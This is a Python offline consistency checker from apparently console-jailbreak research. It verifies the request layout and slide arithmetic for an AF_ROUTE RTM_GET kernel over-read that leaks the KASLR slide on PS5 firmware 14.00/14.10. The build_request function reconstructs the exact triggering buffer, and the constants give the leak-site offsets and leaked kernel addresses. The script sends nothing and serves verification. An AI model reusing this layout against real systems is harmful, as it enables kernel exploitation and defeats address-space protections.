#!/usr/bin/env python3
"""Offline consistency axis for the AF_ROUTE RTA_AUTHOR KASLR *firing recipe*.

The AF_ROUTE RTM_GET over-read ("RTA_AUTHOR slide leak") fires on 14.00 only with
the MotoSquid `payload.probe25.js` request layout -- `rtm_msglen=0x1f0`,
`rtm_addrs=0x41`, an OVERSIZED RTA_DST `sa_len=0x58`, and an RTA_AUTHOR
`sa_len=0xff`. The oversized DST is what drives the copy past the request so the
AUTHOR region of the reply reflects kernel-stack data. The fork's shipped
`exploit/native/kernel.js` `kernel_kaslr_leak` (and `poc/payload.js`) build a
DIFFERENT, NON-firing request (`HDR=92`, normal DST `sa_len=28`,
`rtm_addrs=0x59`); rebuilding them to the firing recipe is a behaviour-changing,
console-dependent reconstruction, tracked as D14 in
`findings/EXPLOIT_CODE_REVIEW_2026-12-11.md` and deliberately NOT applied
(document, not fix).

Until this tool, the only executable checks of the firing recipe
(`tools/tests/verify_1400_api.js`, `tools/tests/echo_boundary.js`) fetched
sanechkin79's bytes LIVE from `ZigZagBoi1/PS5-14.10-Research` (an out-of-scope
repo) plus a Windows host log, so neither runs in CI nor offline, and the recipe
the console handoff's Phase E depends on was unpinned in the offline gate. This
module pins it, self-contained and offline: it

  1. reconstructs the firing-recipe REQUEST buffer from the documented field map
     and asserts every byte-verified field reads back at its offset (structural;
     NOT byte-identical to the capture -- undocumented header/pad bytes are
     filler, so its SHA-256 is NOT the recipe's -- the SHA is pinned separately
     as a provenance string);
  2. asserts the over-read GEOMETRY (reply length, rtm_addrs algebra, the 28-byte
     echo -> kernel-data boundary and its two honest counts, the four canonical
     leak sites inside the kernel-data region);
  3. asserts the SLIDE ARITHMETIC that is the finding's load-bearing claim -- the
     boot-A implied RVAs vs the reported slide, the slide-independent inter-site
     deltas, the low16 invariants, the uniform 14.00<->14.10 cross-build delta,
     and the per-boot (A-E) reconstruction;
  4. pins the SHA-256 request/reply provenance strings and cross-checks that the
     committed evidence files still carry every canonical literal (so a silent
     edit to a qword or hash in the docs is caught by the gate).

HONEST GRADE (carried in --report and asserted non-empty):
  * 14.00 boot A: grade S -- sanechkin79's boot-A request+reply bytes published on
    issue #357 and byte-verified offline (findings/ISSUE_357_1400_RTM_GET_VERDICT_
    2026-12-11.md). NOT [M]/PROVEN: no local console capture.
  * Boots B-E, the "five cold boots" count, and all ABSOLUTE slides: [R] --
    reporter-asserted; B-E have no reply hex, only truncated, unrecomputable
    SHA-256s; what is checked for them here is internal arithmetic only.
  * 14.10: [M] on upstream's bench, NOT reproduced in this tree.
  It is a read-only per-boot SLIDE leak with cross-check sites -- NOT an absolute
  base (per-firmware RVAs still needed), NOT kernel R/W, and distinct from
  CVE-2026-3038 (the PF_ROUTE overflow).

The tool proves nothing about hardware, sends nothing anywhere, and reads only
committed files. Offline, read-only.
"""
import argparse
import re
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent

# ---------------------------------------------------------------------------
# Canonical firing-recipe spec (all values byte-verified in
# findings/ISSUE_357_1400_RTM_GET_VERDICT_2026-12-11.md against the #357 bytes).
# ---------------------------------------------------------------------------
REQ_LEN = 0x1F0            # rtm_msglen; the request is 496 bytes
RTM_VERSION = 5            # @+2
RTM_TYPE_GET = 4           # @+3 (RTM_GET)
RTM_SEQ = 0x1234           # @+20, echoed in the reply

# route-address bitmask (sys/net/route.h)
RTA_DST, RTA_GATEWAY, RTA_NETMASK, RTA_AUTHOR = 0x01, 0x02, 0x04, 0x40
REQ_ADDRS = RTA_DST | RTA_AUTHOR               # 0x41
REP_ADDRS = RTA_DST | RTA_GATEWAY | RTA_NETMASK | RTA_AUTHOR  # 0x47

AF_INET, AF_INET6 = 2, 28

# RTA_DST sockaddr, placed at +0x98 (the recipe's "HDR" size). Oversized sa_len.
DST_OFF, DST_SALEN = 0x98, 0x58
DST_ADDR_OFF, DST_ADDR = 0x9C, 0x0100007F      # 127.0.0.1, little-endian u32

# RTA_AUTHOR sockaddr, placed at +0xf0. Oversized sa_len 0xff, AF_INET6.
AUTHOR_OFF, AUTHOR_SALEN = 0xF0, 0xFF
# 14 tagged marker qwords 0x0000dead0000000N immediately after the AUTHOR header.
MARKERS_OFF, MARKER_COUNT = 0xF8, 14
MARKER_BASE = 0x0000DEAD00000000
PAD = 0xAA                                     # port filler / trailing fill byte

# Reply (boot A). recv() returned 0x1c8; the published block is the 496-byte
# receive buffer with the message in the first 0x1c8 bytes.
REP_MSGLEN = 0x1C8
ECHO_OFF = 0xC8            # the request AUTHOR prefix is echoed from here
ECHO_BYTES = 28            # byte-granular echo length -> kernel data at +0xe4
KERN_OFF = ECHO_OFF + ECHO_BYTES           # 0xe4, first wholly-kernel byte
ALIGNED_BOUNDARY = 0xE0    # qword-aligned view: the 0xe0 qword is MIXED

# Four canonical leak sites (reply-relative offsets) and boot-A values (14.00).
SITES = (0x110, 0x138, 0x170, 0x180)
BOOT_A = {
    0x110: 0xFFFFFFFF8CFB3DB7,
    0x138: 0xFFFFFFFF8ED4D910,
    0x170: 0xFFFFFFFF9012C310,
    0x180: 0xFFFFFFFF8D2D8650,
}
# 14.10 pid-217 ledger values (upstream bench; [M] there, not reproduced here).
BUILD_1410 = {
    0x110: 0xFFFFFFFFD3643DB7,
    0x138: 0xFFFFFFFFD53DD910,
    0x170: 0xFFFFFFFFD67BC310,
    0x180: 0xFFFFFFFFD3968650,
}
LEAK_BASE = 0xFFFFFFFF80000000   # MotoSquid's reference base (NOT text base 0x80210000)
SLIDE_A = 0xC5D0000              # boot A reported slide
IMPLIED_RVA = {                  # leaked - (LEAK_BASE + SLIDE_A), per site
    0x110: 0x9E3DB7,
    0x138: 0x277D910,
    0x170: 0x3B5C310,
    0x180: 0xD08650,
}
INTERSITE = {                    # slide-independent inter-site deltas
    (0x138, 0x110): 0x1D99B59,
    (0x170, 0x138): 0x13DEA00,
    (0x180, 0x110): 0x324899,
}
CROSS_BUILD_DELTA = 0x46690000   # 14.10 - 14.00(boot A), uniform at all four sites
LOW16 = {0x110: 0x3DB7, 0x138: 0xD910, 0x170: 0xC310, 0x180: 0x8650}

# Per-boot reported slides (A-E). B-E are [R] table rows (no reply hex).
BOOT_SLIDES = {
    "A": 0xC5D0000,
    "B": 0x19EE0000,
    "C": 0x5C9F0000,
    "D": 0x48E20000,
    "E": 0x92A0000,
}

# SHA-256 provenance (the hashes of sanechkin79's real bytes, recomputed and
# matched in the #357 verdict -- NOT the hash of the reconstruction below).
SHA_REQUEST = "8463a9b1a656ba8374045fa1f0fe79704a61933a613c5309eda2f107ce63db4f"
SHA_REPLY_A = "7efcba503e91f77c4f888425a48560072a757832d28dabef85c7de50b673c49f"

# Committed evidence files that must keep carrying the canonical literals.
EVIDENCE_FILES = (
    "findings/ISSUE_357_1400_RTM_GET_VERDICT_2026-12-11.md",
    "tools/tests/verify_1400_api.js",
    "findings/kernel/af_route_leak_status.md",
)

GRADE = (
    "14.00 boot A: grade S (sanechkin79 #357 bytes, byte-verified offline; not "
    "M/PROVEN -- no local console capture). Boots B-E / five-boot count / absolute "
    "slides: [R] (reporter-asserted; B-E arithmetic only, no reply hex). 14.10: "
    "[M] upstream bench, not reproduced here. Read-only per-boot slide with "
    "cross-check sites -- not an absolute base, not kernel R/W, distinct from "
    "CVE-2026-3038."
)


def build_request():
    """Reconstruct the firing-recipe request from the documented field map.

    Structural only: undocumented header/pad bytes are PAD filler, so the buffer
    is NOT byte-identical to the capture and its SHA-256 is NOT SHA_REQUEST. Its
    purpose is to prove the documented fields fit at their offsets without
    overlap inside a 0x1f0 message, and to give the console session a concrete,
    placeable layout.
    """
    import struct

    buf = bytearray(b"\x00" * REQ_LEN)
    struct.pack_into("<H", buf, 0, REQ_LEN)        # rtm_msglen @+0
    buf[2] = RTM_VERSION                            # @+2
    buf[3] = RTM_TYPE_GET                           # @+3
    struct.pack_into("<I", buf, 12, REQ_ADDRS)     # rtm_addrs @+12
    struct.pack_into("<I", buf, 20, RTM_SEQ)       # rtm_seq @+20
    # RTA_DST @+0x98
    buf[DST_OFF] = DST_SALEN
    buf[DST_OFF + 1] = AF_INET
    buf[DST_OFF + 2] = PAD                          # port filler 0xaaaa
    buf[DST_OFF + 3] = PAD
    struct.pack_into("<I", buf, DST_ADDR_OFF, DST_ADDR)
    # RTA_AUTHOR @+0xf0
    buf[AUTHOR_OFF] = AUTHOR_SALEN
    buf[AUTHOR_OFF + 1] = AF_INET6
    # 14 marker qwords @+0xf8
    for k in range(MARKER_COUNT):
        struct.pack_into("<Q", buf, MARKERS_OFF + 8 * k, MARKER_BASE + k)
    # trailing fill to end of message
    for i in range(MARKERS_OFF + 8 * MARKER_COUNT, REQ_LEN):
        buf[i] = PAD
    return bytes(buf)


def checks():
    """Return a list of (tag, ok, detail). Pure; no I/O except EVIDENCE_FILES."""
    import struct

    out = []

    def chk(tag, cond, detail=""):
        out.append((tag, bool(cond), detail))

    # --- group 1: request layout (reconstruct + read back) ---
    req = build_request()
    chk("request length is 0x1f0 (496)", len(req) == REQ_LEN, hex(len(req)))
    chk("rtm_msglen @+0 == 0x1f0", struct.unpack_from("<H", req, 0)[0] == REQ_LEN)
    chk("version 5 @+2, type 4 (RTM_GET) @+3", req[2] == RTM_VERSION and req[3] == RTM_TYPE_GET,
        f"{req[2]}/{req[3]}")
    chk("rtm_addrs @+12 == 0x41 (RTA_DST|RTA_AUTHOR)",
        struct.unpack_from("<I", req, 12)[0] == REQ_ADDRS and REQ_ADDRS == 0x41)
    chk("rtm_seq @+20 == 0x1234", struct.unpack_from("<I", req, 20)[0] == RTM_SEQ)
    chk("RTA_DST @+0x98: sa_len 0x58, AF_INET(2)", req[DST_OFF] == DST_SALEN and req[DST_OFF + 1] == AF_INET,
        f"{req[DST_OFF]:#x}/{req[DST_OFF + 1]}")
    chk("RTA_DST addr @+0x9c == 127.0.0.1 (0x0100007f)",
        struct.unpack_from("<I", req, DST_ADDR_OFF)[0] == DST_ADDR)
    chk("RTA_AUTHOR @+0xf0: sa_len 0xff, AF_INET6(28)",
        req[AUTHOR_OFF] == AUTHOR_SALEN and req[AUTHOR_OFF + 1] == AF_INET6,
        f"{req[AUTHOR_OFF]:#x}/{req[AUTHOR_OFF + 1]}")
    markers_ok = all(
        struct.unpack_from("<Q", req, MARKERS_OFF + 8 * k)[0] == MARKER_BASE + k
        for k in range(MARKER_COUNT)
    )
    chk("14 markers 0x0000dead000N @+0xf8..+0x167", markers_ok and MARKERS_OFF + 8 * MARKER_COUNT == 0x168,
        f"span 0x{MARKERS_OFF:x}..0x{MARKERS_OFF + 8 * MARKER_COUNT - 1:x}")
    chk("AUTHOR declared extent 0xf0+0xff=0x1ef fits in 0x1f0",
        AUTHOR_OFF + AUTHOR_SALEN == 0x1EF and AUTHOR_OFF + AUTHOR_SALEN < REQ_LEN)

    # --- group 2: over-read geometry (why it fires) ---
    chk("reply message len 0x1c8 within 496-byte buffer; 40 trailing bytes",
        REP_MSGLEN < REQ_LEN and REQ_LEN - REP_MSGLEN == 40)
    chk("reply rtm_addrs 0x47 == request 0x41 | GATEWAY|NETMASK (route rebuilt, AUTHOR kept)",
        REP_ADDRS == (REQ_ADDRS | RTA_GATEWAY | RTA_NETMASK) and REP_ADDRS == 0x47)
    chk("echo 28 bytes from +0xc8 -> kernel data first byte +0xe4",
        ECHO_OFF + ECHO_BYTES == KERN_OFF and KERN_OFF == 0xE4)
    chk("qword-aligned boundary +0xe0 straddles the +0xe4 byte boundary (two honest counts)",
        ALIGNED_BOUNDARY < KERN_OFF < ALIGNED_BOUNDARY + 8)
    sites_ok = all(KERN_OFF <= s < REP_MSGLEN and s % 8 == 0 for s in SITES)
    chk("4 canonical sites 8-aligned inside kernel region [0xe4,0x1c8)", sites_ok,
        ",".join(hex(s) for s in SITES))

    # --- group 3: slide arithmetic (boot A) ---
    rva_ok = all(BOOT_A[s] - (LEAK_BASE + SLIDE_A) == IMPLIED_RVA[s] for s in SITES)
    chk("boot-A implied RVAs = leaked-(base+slide) match the ledger", rva_ok,
        "/".join(hex(IMPLIED_RVA[s]) for s in SITES))
    inter_ok = all(BOOT_A[hi] - BOOT_A[lo] == d for (hi, lo), d in INTERSITE.items())
    chk("slide-independent inter-site deltas (0x1d99b59/0x13dea00/0x324899)", inter_ok)
    low_ok = all(BOOT_A[s] & 0xFFFF == LOW16[s] for s in SITES)
    chk("boot-A low16 == 3db7/d910/c310/8650", low_ok)

    # --- group 4: cross-build (14.10 ledger) ---
    cross_ok = all(BUILD_1410[s] - BOOT_A[s] == CROSS_BUILD_DELTA for s in SITES)
    chk("uniform 14.10-14.00(bootA) delta +0x46690000 at all 4 sites", cross_ok)
    chk("low16 identical across builds (both 3db7/d910/c310/8650)",
        all(BUILD_1410[s] & 0xFFFF == LOW16[s] for s in SITES))

    # --- group 5: per-boot (A-E) consistency ---
    aligned_ok = all(sl % 0x10000 == 0 for sl in BOOT_SLIDES.values())
    chk("every reported slide is 0x10000-aligned (so low16 is slide-invariant)", aligned_ok)
    recon_ok = True
    for sl in BOOT_SLIDES.values():
        q = {s: LEAK_BASE + sl + IMPLIED_RVA[s] for s in SITES}
        if not all(q[s] & 0xFFFF == LOW16[s] for s in SITES):
            recon_ok = False
        if not all(q[hi] - q[lo] == d for (hi, lo), d in INTERSITE.items()):
            recon_ok = False
    chk("per-boot A-E reconstruction reproduces low16 + inter-site deltas", recon_ok)

    # --- group 6: provenance + grade ---
    hexre = re.compile(r"^[0-9a-f]{64}$")
    chk("request SHA-256 is 64-hex and the pinned canonical value", bool(hexre.match(SHA_REQUEST)),
        SHA_REQUEST[:12] + "...")
    chk("reply(boot A) SHA-256 is 64-hex and the pinned canonical value", bool(hexre.match(SHA_REPLY_A)),
        SHA_REPLY_A[:12] + "...")
    chk("honest grade sentinel present", bool(GRADE) and "grade S" in GRADE and "[R]" in GRADE)

    # --- group 7: committed-evidence doc sync (silent-edit guard) ---
    literals = [f"{BOOT_A[s]:016x}"[-8:] for s in SITES] + [SHA_REQUEST, SHA_REPLY_A]
    texts = {}
    for rel in EVIDENCE_FILES:
        p = ROOT / rel
        texts[rel] = p.read_text(encoding="utf-8", errors="replace").lower() if p.is_file() else ""
    missing = [lit for lit in literals if not any(lit in t for t in texts.values())]
    chk("every canonical qword low32 + both SHA-256s still present in committed evidence",
        not missing, "missing: " + (",".join(missing) if missing else "none"))

    return out


def summary():
    """One canonical line; embedded verbatim in the report doc for a sync test."""
    res = checks()
    passed = sum(1 for _, ok, _ in res if ok)
    return (
        f"{passed}/{len(res)} AF_ROUTE firing-recipe checks pass (request layout, "
        f"over-read geometry, slide arithmetic, cross-build delta, per-boot A-E, "
        f"provenance, doc-sync). Firing recipe: rtm_msglen=0x1f0, rtm_addrs=0x41, "
        f"RTA_DST sa_len=0x58 @+0x98, RTA_AUTHOR sa_len=0xff @+0xf0; sites "
        f"+0x110/+0x138/+0x170/+0x180."
    )


def main(argv=None):
    ap = argparse.ArgumentParser(description="AF_ROUTE firing-recipe offline cross-check")
    ap.add_argument("--check", action="store_true", help="exit non-zero if any check fails")
    ap.add_argument("--report", action="store_true", help="print the full check list + grade")
    args = ap.parse_args(argv)

    res = checks()
    failures = [(tag, detail) for tag, ok, detail in res if not ok]

    if args.check:
        if failures:
            print(f"FAIL: {len(failures)} AF_ROUTE firing-recipe check(s) failed:")
            for tag, detail in failures:
                print(f"  - {tag}" + (f"  [{detail}]" if detail else ""))
            return 1
        print(f"OK: {len(res)} AF_ROUTE firing-recipe checks pass.")
        return 0

    if args.report:
        print(summary() + "\n")
        for tag, ok, detail in res:
            print(("PASS" if ok else "FAIL") + ": " + tag + (f"  [{detail}]" if detail else ""))
        print("\nGrade: " + GRADE)
        return 1 if failures else 0

    for tag, ok, detail in res:
        print(("PASS" if ok else "FAIL") + ": " + tag + (f"  [{detail}]" if detail else ""))
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
